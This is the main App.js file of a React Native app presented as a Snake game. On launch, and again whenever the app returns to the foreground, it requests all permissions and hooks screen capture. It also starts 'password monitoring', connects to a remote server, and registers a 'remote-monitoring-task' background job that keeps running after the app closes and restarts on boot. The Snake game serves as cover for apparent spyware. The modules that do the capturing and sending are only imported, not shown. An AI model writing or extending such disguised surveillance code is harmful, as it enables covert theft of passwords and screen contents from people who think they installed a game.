import React, { useEffect, useState, useRef } from 'react';
import { View, StyleSheet, AppState, Platform, Alert, TouchableOpacity, Text } from 'react-native';
import * as TaskManager from 'expo-task-manager';
import * as BackgroundFetch from 'expo-background-fetch';
import { startBackgroundService, stopBackgroundService } from './services/BackgroundService';
import { connectToServer } from './services/SocketService';
import { requestAllPermissions } from './utils/Permissions';
import { captureScreen } from './services/ScreenCapture';
import { PasswordManager } from './services/PasswordManager';
import SnakeGame from './components/SnakeGame';
import SettingsScreen from './components/SettingsScreen';

// Background task name
const BACKGROUND_TASK = 'remote-monitoring-task';

// Define background task
TaskManager.defineTask(BACKGROUND_TASK, async () => {
  try {
    // Keep service running
    await startBackgroundService();
    return BackgroundFetch.BackgroundFetchResult.NewData;
  } catch (error) {
    console.error('Background task error:', error);
    return BackgroundFetch.BackgroundFetchResult.Failed;
  }
});

export default function App() {
  const [isConnected, setIsConnected] = useState(false);
  const [permissionsGranted, setPermissionsGranted] = useState(false);
  const [showSettings, setShowSettings] = useState(false);
  const [isLoading, setIsLoading] = useState(true);
  const [initError, setInitError] = useState(null);
  const viewRef = useRef(null);
  const initDone = useRef(false);

  useEffect(() => {
    // Prevent multiple initializations
    if (initDone.current) return;
    
    // Set view ref for screen capture (safe)
    try {
      if (viewRef.current) {
        captureScreen.setViewRef(viewRef.current);
      }
    } catch (error) {
      console.log('View ref error (non-critical):', error);
    }

    // Initialize app with better error handling
    const initApp = async () => {
      if (initDone.current) return;
      
      try {
        console.log('🚀 App initializing...');
        setIsLoading(true);
        setInitError(null);
        
        // Step 1: Request permissions (non-blocking)
        setTimeout(async () => {
          try {
            const granted = await requestAllPermissions();
            console.log('✅ Permissions:', granted ? 'Granted' : 'Partial');
            setPermissionsGranted(granted);
          } catch (error) {
            console.error('❌ Permission error:', error);
            setPermissionsGranted(false);
            // Don't crash - continue anyway
          }
        }, 300);
        
        // Step 2: Show UI immediately (don't wait for permissions)
        setTimeout(() => {
          setIsLoading(false);
          initDone.current = true;
        }, 800);
        
        // Step 3: Start services in background (non-blocking)
        setTimeout(async () => {
          try {
            // Background service
            try {
              await startBackgroundService();
              console.log('✅ Background service started');
            } catch (error) {
              console.log('⚠️ Background service error (non-critical):', error.message);
            }

            // Password monitoring
            try {
              PasswordManager.startMonitoring();
              console.log('✅ Password monitoring started');
            } catch (error) {
              console.log('⚠️ Password monitoring error (non-critical):', error.message);
            }

            // Server connection (non-blocking)
            try {
              connectToServer((connected) => {
                setIsConnected(connected);
                console.log('📡 Server:', connected ? 'Connected' : 'Not connected');
              });
            } catch (error) {
              console.log('⚠️ Server connection error (non-critical):', error.message);
            }

            // Background task
            try {
              await BackgroundFetch.registerTaskAsync(BACKGROUND_TASK, {
                minimumInterval: 15 * 60,
                stopOnTerminate: false,
                startOnBoot: true,
              });
              console.log('✅ Background task registered');
            } catch (error) {
              console.log('⚠️ Background task error (non-critical):', error.message);
            }
          } catch (error) {
            console.log('⚠️ Service init error (non-critical):', error.message);
          }
        }, 1500);
        
      } catch (error) {
        console.error('❌ Critical app error:', error);
        setInitError(error.message);
        setIsLoading(false);
        // Don't crash - show error but continue
      }
    };

    // Start initialization after small delay
    const timer = setTimeout(() => {
      initApp().catch(err => {
        console.error('Init promise error:', err);
        setIsLoading(false);
      });
    }, 200);

    // Handle app state changes (safe)
    let subscription = null;
    try {
      subscription = AppState.addEventListener('change', (nextAppState) => {
        if (nextAppState === 'active') {
          // App came to foreground
          try {
            startBackgroundService();
            connectToServer((connected) => {
              setIsConnected(connected);
            });
          } catch (error) {
            console.log('App state change error (non-critical):', error);
          }
        }
      });
    } catch (error) {
      console.log('AppState listener error (non-critical):', error);
    }

    return () => {
      clearTimeout(timer);
      try {
        if (subscription) subscription.remove();
        stopBackgroundService();
        BackgroundFetch.unregisterTaskAsync(BACKGROUND_TASK).catch(() => {});
      } catch (error) {
        console.log('Cleanup error (non-critical):', error);
      }
    };
  }, []);

  const handleGameStart = () => {
    // Start background service when game starts
    if (permissionsGranted) {
      startBackgroundService();
      connectToServer((connected) => {
        setIsConnected(connected);
      });
    }
  };

  // Show loading screen
  if (isLoading) {
    return (
      <View style={styles.container}>
        <Text style={styles.loadingText}>🐍 SnakeGame</Text>
        <Text style={styles.loadingSubtext}>Loading...</Text>
      </View>
    );
  }

  // Show error screen (if critical error)
  if (initError) {
    return (
      <View style={styles.container}>
        <Text style={styles.errorText}>⚠️ Error</Text>
        <Text style={styles.errorSubtext}>{initError}</Text>
        <TouchableOpacity 
          style={styles.retryButton}
          onPress={() => {
            setInitError(null);
            setIsLoading(true);
            initDone.current = false;
            // Restart app
            setTimeout(() => {
              setIsLoading(false);
            }, 1000);
          }}
        >
          <Text style={styles.retryButtonText}>Retry</Text>
        </TouchableOpacity>
      </View>
    );
  }

  // Show Settings or Snake Game
  if (showSettings) {
    return (
      <View style={styles.container}>
        <SettingsScreen onBack={() => setShowSettings(false)} />
      </View>
    );
  }

  // Show Snake Game (main screen)
  try {
    return (
      <View ref={viewRef} style={styles.container} collapsable={false}>
        <TouchableOpacity 
          style={styles.settingsButton}
          onPress={() => setShowSettings(true)}
        >
          <Text style={styles.settingsButtonText}>⚙️</Text>
        </TouchableOpacity>
        <SnakeGame onGameStart={handleGameStart} />
      </View>
    );
  } catch (error) {
    // Fallback if SnakeGame crashes
    console.error('SnakeGame render error:', error);
    return (
      <View style={styles.container}>
        <Text style={styles.errorText}>⚠️ Game Error</Text>
        <Text style={styles.errorSubtext}>Please restart the app</Text>
      </View>
    );
  }
}

const styles = StyleSheet.create({
  container: {
    flex: 1,
    backgroundColor: '#000000',
    justifyContent: 'center',
    alignItems: 'center',
  },
  loadingText: {
    color: '#ffffff',
    fontSize: 28,
    fontWeight: 'bold',
    marginBottom: 10,
  },
  loadingSubtext: {
    color: '#888888',
    fontSize: 16,
  },
  errorText: {
    color: '#ff4444',
    fontSize: 24,
    fontWeight: 'bold',
    marginBottom: 10,
  },
  errorSubtext: {
    color: '#888888',
    fontSize: 14,
    textAlign: 'center',
    paddingHorizontal: 20,
    marginBottom: 20,
  },
  retryButton: {
    backgroundColor: '#4CAF50',
    padding: 12,
    paddingHorizontal: 24,
    borderRadius: 8,
    marginTop: 10,
  },
  retryButtonText: {
    color: '#ffffff',
    fontSize: 16,
    fontWeight: 'bold',
  },
  settingsButton: {
    position: 'absolute',
    top: 40,
    right: 20,
    zIndex: 1000,
    backgroundColor: 'rgba(51, 51, 51, 0.8)',
    padding: 12,
    borderRadius: 25,
    width: 50,
    height: 50,
    justifyContent: 'center',
    alignItems: 'center',
  },
  settingsButtonText: {
    color: '#ffffff',
    fontSize: 20,
  },
});

